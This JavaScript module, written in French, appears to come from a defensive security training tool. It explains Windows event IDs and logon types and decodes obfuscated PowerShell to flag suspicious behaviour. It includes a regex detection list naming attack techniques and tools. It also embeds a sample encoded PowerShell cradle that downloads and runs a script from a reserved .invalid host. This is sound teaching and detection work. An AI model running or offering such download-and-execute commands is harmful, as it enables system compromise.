// Salle 10 — Salle Windows : journaux d'événements et PowerShell
(() => {
  // [id, journal, nom, pourquoi c'est intéressant, gravité]
  const EVENTS = [
    [4624, 'Security', 'Ouverture de session réussie', 'Regarder le type de logon : 2 interactif, 3 réseau, 10 RDP. Un type 3 ou 10 depuis une IP inconnue mérite une enquête.', 'info'],
    [4625, 'Security', 'Échec d\'ouverture de session', 'Des rafales = force brute ou password spraying. Le code d\'état dit pourquoi (0xC000006A mauvais mot de passe, 0xC0000064 compte inexistant).', 'warn'],
    [4634, 'Security', 'Fermeture de session', 'Avec le Logon ID de la 4624, donne la durée de la session.', 'info'],
    [4648, 'Security', 'Connexion avec identifiants explicites', 'runas ou mouvement latéral (PsExec, Mimikatz pass-the-hash).', 'warn'],
    [4672, 'Security', 'Privilèges spéciaux attribués à la session', 'Connexion d\'un compte admin. À croiser avec 4624.', 'info'],
    [4688, 'Security', 'Création de processus', 'Avec l\'audit de ligne de commande activé, c\'est l\'un des journaux les plus utiles : powershell -enc, certutil, rundll32…', 'warn'],
    [4697, 'Security', 'Service installé', 'Persistance ou exécution à distance (PsExec installe PSEXESVC).', 'bad'],
    [4698, 'Security', 'Tâche planifiée créée', 'Persistance classique des malwares.', 'bad'],
    [4702, 'Security', 'Tâche planifiée modifiée', 'Un attaquant peut détourner une tâche légitime existante.', 'warn'],
    [4719, 'Security', 'Stratégie d\'audit modifiée', 'Quelqu\'un réduit ce qui est journalisé : très suspect.', 'bad'],
    [4720, 'Security', 'Compte utilisateur créé', 'Compte de porte dérobée ?', 'warn'],
    [4722, 'Security', 'Compte activé', 'Réactivation d\'un vieux compte (ex. Invité).', 'warn'],
    [4724, 'Security', 'Réinitialisation de mot de passe', 'Par un admin sur un autre compte : légitime ou prise de contrôle.', 'warn'],
    [4728, 'Security', 'Membre ajouté à un groupe global de sécurité', 'Surveiller « Admins du domaine ».', 'bad'],
    [4732, 'Security', 'Membre ajouté à un groupe local de sécurité', 'Surveiller « Administrateurs ».', 'bad'],
    [4740, 'Security', 'Compte verrouillé', 'Conséquence d\'une force brute (ou d\'un mot de passe oublié).', 'warn'],
    [4756, 'Security', 'Membre ajouté à un groupe universel', 'Surveiller « Admins de l\'entreprise ».', 'bad'],
    [4768, 'Security', 'Ticket Kerberos TGT demandé', 'AS-REP roasting si la pré-authentification est désactivée (type de chiffrement 0x17 = RC4).', 'info'],
    [4769, 'Security', 'Ticket de service Kerberos demandé', 'Beaucoup de demandes en RC4 (0x17) pour des comptes de service = Kerberoasting.', 'warn'],
    [4771, 'Security', 'Échec de pré-authentification Kerberos', 'Équivalent Kerberos de 4625 : spraying sur le domaine.', 'warn'],
    [4776, 'Security', 'Validation d\'identifiants NTLM', 'NTLM encore utilisé : relais NTLM, pass-the-hash.', 'info'],
    [4798, 'Security', 'Énumération des groupes locaux d\'un utilisateur', 'Reconnaissance (net user, BloodHound).', 'warn'],
    [5140, 'Security', 'Accès à un partage réseau', 'ADMIN$ ou C$ = administration à distance ou mouvement latéral.', 'warn'],
    [5145, 'Security', 'Accès détaillé à un fichier partagé', 'Volumineux mais précis : quel fichier via quel partage.', 'info'],
    [1102, 'Security', 'Journal de sécurité effacé', 'Un attaquant efface ses traces. Alerte prioritaire.', 'bad'],
    [104, 'System', 'Journal effacé (autre journal)', 'Même logique que 1102.', 'bad'],
    [7045, 'System', 'Nouveau service installé', 'Persistance ; regarder le chemin de l\'exécutable (Temp, AppData, cmd /c…).', 'bad'],
    [7036, 'System', 'Service démarré ou arrêté', 'Arrêt de l\'antivirus ou du pare-feu ?', 'info'],
    [7040, 'System', 'Type de démarrage d\'un service modifié', 'Désactivation de Windows Defender, par exemple.', 'warn'],
    [4104, 'PowerShell/Operational', 'Bloc de script PowerShell journalisé', 'Contient le code réellement exécuté, déjà désobfusqué. Or pur en investigation.', 'warn'],
    [4103, 'PowerShell/Operational', 'Journalisation de module PowerShell', 'Commandes et paramètres exécutés.', 'info'],
    [1, 'Sysmon', 'Création de processus (Sysmon)', 'Ligne de commande, hash et processus parent : Word qui lance PowerShell = macro malveillante.', 'warn'],
    [3, 'Sysmon', 'Connexion réseau (Sysmon)', 'Quel processus parle à quelle IP.', 'info'],
    [11, 'Sysmon', 'Fichier créé (Sysmon)', 'Dépôt de charge dans Temp ou Startup.', 'info'],
    [13, 'Sysmon', 'Valeur de registre modifiée (Sysmon)', 'Clés Run/RunOnce = persistance.', 'warn'],
    [22, 'Sysmon', 'Requête DNS (Sysmon)', 'Domaines contactés par processus : utile contre le C2.', 'info'],
    [1116, 'Defender/Operational', 'Logiciel malveillant détecté', 'Nom de la menace et chemin du fichier.', 'bad'],
    [5001, 'Defender/Operational', 'Protection en temps réel désactivée', 'Souvent la première action d\'un attaquant admin.', 'bad'],
  ];
  const LOGON_TYPES = { 2: 'Interactif (clavier)', 3: 'Réseau (partage, SMB)', 4: 'Batch (tâche planifiée)', 5: 'Service', 7: 'Déverrouillage', 8: 'Réseau en clair', 9: 'Nouvelles identités (runas /netonly)', 10: 'Bureau à distance (RDP)', 11: 'Identifiants en cache' };

  // --- PowerShell ---
  const SUSPICIOUS = [
    [/\b(iex|invoke-expression)\b/i, 'Exécute une chaîne comme du code (IEX)'],
    [/downloadstring|downloadfile|invoke-webrequest|\biwr\b|net\.webclient|start-bitstransfer|\bcurl\b|\bwget\b/i, 'Télécharge quelque chose depuis Internet'],
    [/-(nop|noprofile)\b/i, 'Ignore le profil PowerShell (-nop)'],
    [/-w(indowstyle)?\s+h(idden)?\b/i, 'Fenêtre cachée (-w hidden)'],
    [/-(ep|exec|executionpolicy)\s+bypass/i, 'Contourne la politique d\'exécution'],
    [/frombase64string/i, 'Décode du Base64 à l\'exécution'],
    [/amsi(utils|initfailed|scanbuffer)/i, 'Tentative de désactiver AMSI (antivirus)'],
    [/set-mppreference|add-mppreference.*exclusion/i, 'Modifie Windows Defender'],
    [/virtualalloc|\[system\.runtime\.interopservices\.marshal\]|add-type.*dllimport/i, 'Appels mémoire bas niveau (injection de shellcode)'],
    [/new-object\s+.*io\.compression|gzipstream|deflatestream/i, 'Décompresse une charge en mémoire'],
    [/\[char\]\s*\d+/i, 'Caractères construits par code ([char]73…)'],
    [/-join|\breverse\b|-replace|-f\s*['"]/i, 'Reconstruction de chaîne (concaténation, format, remplacement)'],
    [/mimikatz|sekurlsa|invoke-(mimikatz|shellcode|kerberoast)|powersploit|empire/i, 'Outil offensif connu'],
    [/schtasks|register-scheduledtask|new-service|currentversion\\run/i, 'Mise en place de persistance'],
  ];
  function decodeUtf16(b64) {
    const b = H.fromB64(b64); let s = '';
    for (let i = 0; i + 1 < b.length; i += 2) s += String.fromCharCode(b[i] | (b[i + 1] << 8));
    return s;
  }
  function deobfuscate(input) {
    const layers = []; let cur = input.trim();
    for (let i = 0; i < 6; i++) {
      let next = null, how = null;
      const enc = cur.match(/-e(?:nc(?:odedcommand)?|c)?\s+["']?([A-Za-z0-9+/=]{16,})["']?/i);
      const fb = cur.match(/frombase64string\(\s*['"]([A-Za-z0-9+/=]{16,})['"]\s*\)/i);
      if (enc) { try { next = decodeUtf16(enc[1]); how = 'Base64 UTF-16LE (-EncodedCommand)'; } catch {} }
      else if (fb) {
        try { const bytes = H.fromB64(fb[1]); const t = (bytes[1] === 0 && bytes.length > 2) ? decodeUtf16(fb[1]) : H.toText(bytes); if (H.printable(H.toBytes(t))) { next = cur.replace(fb[0], `'${t.replace(/'/g, "''")}'`); how = 'FromBase64String'; } } catch {}
      }
      if (!next) {
        // [char]73+[char]69+[char]88  →  'IEX'
        let t = cur.replace(/(\[char\]\s*\d+\s*\+?\s*)+/gi, m => "'" + [...m.matchAll(/\d+/g)].map(x => String.fromCharCode(+x[0])).join('') + "'");
        // 'Inv'+'oke' → 'Invoke'
        for (let k = 0; k < 10; k++) { const t2 = t.replace(/'([^']*)'\s*\+\s*'([^']*)'/g, "'$1$2'").replace(/"([^"]*)"\s*\+\s*"([^"]*)"/g, '"$1$2"'); if (t2 === t) break; t = t2; }
        // "{1}{0}" -f 'X','IE'
        t = t.replace(/\(?\s*["']((?:\{\d+\})+)["']\s*-f\s*((?:'[^']*'\s*,?\s*)+)\)?/gi, (m, fmt, args) => { const a = [...args.matchAll(/'([^']*)'/g)].map(x => x[1]); return "'" + fmt.replace(/\{(\d+)\}/g, (_, n) => a[+n] ?? '') + "'"; });
        // backticks d'échappement : I`E`X → IEX
        t = t.replace(/`(?=[a-z])/gi, '');
        if (t !== cur) { next = t; how = 'Recollage de chaînes ([char], +, -f, `)'; }
      }
      if (!next || next === cur) break;
      layers.push({ how, text: next }); cur = next;
    }
    const final = cur;
    const iocs = {
      urls: [...new Set(final.match(/https?:\/\/[^\s'")]+/gi) || [])],
      ips: [...new Set(final.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || [])],
      files: [...new Set(final.match(/[a-z]:\\[^\s'"]+|%\w+%\\[^\s'"]+|\$env:\w+\\?[^\s'";)]*/gi) || [])],
    };
    const hits = SUSPICIOUS.filter(([re]) => re.test(input) || re.test(final)).map(x => x[1]);
    return { layers, final, iocs, hits };
  }

  // échantillon fictif : télécharge et exécute un script depuis un domaine réservé (.invalid)
  const SAMPLE_PS = (() => {
    const inner = "IEX (New-Object Net.WebClient).DownloadString('http://update-cdn.exemple.invalid/a.ps1')";
    let b = ''; for (const c of inner) b += String.fromCharCode(c.charCodeAt(0), 0);
    return 'powershell.exe -nop -w hidden -ep bypass -enc ' + btoa(b);
  })();

  H.register('windows', {
    num: '10', name: 'Salle Windows', tools: 'Event ID · Types de logon · PowerShell obfusqué',
    intro: 'Une rangée de postes Windows et un contrôleur de domaine sous verre. On y lit les journaux d\'événements et on démonte les commandes PowerShell louches.',
    render(v) {
      H.tabs(v, [
        { id: 'events', label: 'Event ID', render(b) {
          b.innerHTML = `<div class="card"><h3>Encyclopédie des événements Windows</h3><div class="row"><input id="ev-q" style="flex:1" placeholder="Numéro ou mot-clé (4625, kerberos, tâche, effacé…)"><select id="ev-log"><option value="">Tous les journaux</option>${[...new Set(EVENTS.map(e => e[1]))].map(l => `<option>${l}</option>`).join('')}</select></div>
            <div class="scroll"><table class="kv" id="ev-t"></table></div></div>
            <div class="card"><h3>Types d'ouverture de session (champ Logon Type des 4624/4625)</h3><table class="kv">${Object.entries(LOGON_TYPES).map(([k, x]) => `<tr><th style="width:60px" class="mono">${k}</th><td>${x}</td></tr>`).join('')}</table></div>`;
          const draw = () => {
            const q = H.$('#ev-q', b).value.trim().toLowerCase(), lg = H.$('#ev-log', b).value;
            const rows = EVENTS.filter(e => (!lg || e[1] === lg) && (!q || String(e[0]) === q || (e[2] + ' ' + e[3]).toLowerCase().includes(q)));
            H.$('#ev-t', b).innerHTML = '<tr><th>ID</th><th>Journal</th><th>Événement</th><th>Pourquoi le surveiller</th></tr>' + (rows.map(e => `<tr><td class="mono"><span class="tag ${e[4] === 'bad' ? 'bad' : e[4] === 'warn' ? 'warn' : 'ok'}">${e[0]}</span></td><td>${e[1]}</td><td>${e[2]}</td><td>${e[3]}</td></tr>`).join('') || '<tr><td colspan="4">Aucun événement trouvé.</td></tr>');
          };
          H.$('#ev-q', b).oninput = draw; H.$('#ev-log', b).onchange = draw; draw();
          const hint = document.createElement('p'); hint.className = 'hint';
          hint.innerHTML = 'Filtrer en PowerShell : <code>Get-WinEvent -FilterHashtable @{LogName=\'Security\'; Id=4625} -MaxEvents 50</code>';
          b.querySelector('.card').appendChild(hint);
        }},
        { id: 'ps', label: 'Décodeur PowerShell', render(b) {
          b.innerHTML = `<div class="card"><h3>Commande PowerShell suspecte</h3><p class="hint">Rien n'est exécuté : la commande est seulement décodée et lue. L'exemple est fictif (domaine .invalid).</p>
            <textarea id="ps-in" style="min-height:110px">${H.esc(SAMPLE_PS)}</textarea>
            <div class="row" style="margin-top:8px"><button class="btn primary" id="ps-go">Décoder</button><span class="hint" style="margin:0">Gère -EncodedCommand, FromBase64String, [char], concaténations, -f et backticks.</span></div></div><div id="ps-out"></div>`;
          const run = () => {
            const r = deobfuscate(H.$('#ps-in', b).value), o = H.$('#ps-out', b);
            const iocRows = [['URL', r.iocs.urls], ['IP', r.iocs.ips], ['Chemins', r.iocs.files]].filter(x => x[1].length);
            o.innerHTML = `<div class="card"><h3>Code décodé ${r.layers.length ? `(${r.layers.length} couche${r.layers.length > 1 ? 's' : ''})` : ''}</h3>
              ${r.layers.map((l, i) => `<p class="hint" style="margin:8px 0 4px">Couche ${i + 1} — ${l.how}</p><div class="out"></div>`).join('') || '<p class="hint">Aucune couche d\'encodage reconnue.</p>'}</div>
              <div class="grid2"><div class="card"><h3>Comportements repérés</h3>${r.hits.length ? r.hits.map(h => `<p style="margin:5px 0"><span class="tag bad">●</span> ${h}</p>`).join('') : '<p class="hint">Rien de suspect repéré.</p>'}</div>
              <div class="card"><h3>Indicateurs (IOC)</h3>${iocRows.length ? '<table class="kv">' + iocRows.map(([k, l]) => `<tr><th>${k}</th><td class="mono">${l.map(x => H.esc(x.replace(/^http/, 'hxxp').replace(/\./g, '[.]'))).join('<br>')}</td></tr>`).join('') + '</table><p class="hint">Affichés désamorcés (hxxp, [.]) pour éviter un clic accidentel.</p>' : '<p class="hint">Aucun IOC extrait.</p>'}</div></div>`;
            H.$$('.out', o).forEach((el, i) => el.textContent = r.layers[i].text);
            H.setResult('Décodage PowerShell', 'Final : ' + r.final.slice(0, 800) + '\nComportements : ' + r.hits.join(' ; ') + '\nIOC : ' + [...r.iocs.urls, ...r.iocs.ips].join(', '));
            o.querySelector('.card').appendChild(H.askBtn(() => 'Que fait cette commande PowerShell et comment la détecter ou la bloquer ?'));
          };
          H.$('#ps-go', b).onclick = run; run();
        }},
      ]);
    },
    deobfuscate, EVENTS,
    kb: [
      [['4625','echec','échec','spraying'], 'Beaucoup de 4625 sur un seul compte = force brute ; quelques 4625 sur beaucoup de comptes depuis une même source = password spraying (un mot de passe courant testé partout, pour éviter le verrouillage).'],
      [['1102','efface','effacé','traces'], 'L\'événement 1102 (journal Sécurité effacé) est rarement légitime. Si tu le vois, considère que l\'attaquant était admin et pars des journaux centralisés (SIEM), qu\'il n\'a pas pu effacer.'],
      [['kerberoast','4769','kerberos'], 'Kerberoasting : un utilisateur du domaine demande des tickets de service (4769) pour des comptes avec un SPN, puis casse leur mot de passe hors ligne. Signe : rafale de 4769 avec chiffrement 0x17 (RC4). Parade : mots de passe longs pour les comptes de service, ou gMSA.'],
      [['powershell','-enc','encodedcommand','obfusc'], '-EncodedCommand prend du Base64 de texte UTF-16LE. Les attaquants l\'utilisent pour éviter les problèmes de guillemets et cacher le code. Les journaux 4104 (Script Block Logging) montrent le code une fois décodé : active-les par GPO.'],
      [['amsi'], 'AMSI permet à l\'antivirus d\'inspecter le code PowerShell juste avant son exécution, même s\'il a été désobfusqué en mémoire. Les attaquants tentent donc souvent de le désactiver en premier (amsiInitFailed).'],
      [['sysmon'], 'Sysmon (Sysinternals) ajoute des journaux bien plus riches : processus avec parent et hash (ID 1), connexions réseau (3), registre (13), DNS (22). Configuration de départ conseillée : celle de SwiftOnSecurity ou d\'Olaf Hartong.'],
      [['logon','type 3','type 10','rdp'], 'Logon type 3 = accès réseau (partage SMB, PsExec), type 10 = RDP, type 2 = devant le clavier. Un compte de service qui fait du type 10, c\'est anormal.'],
    ],
  });
})();
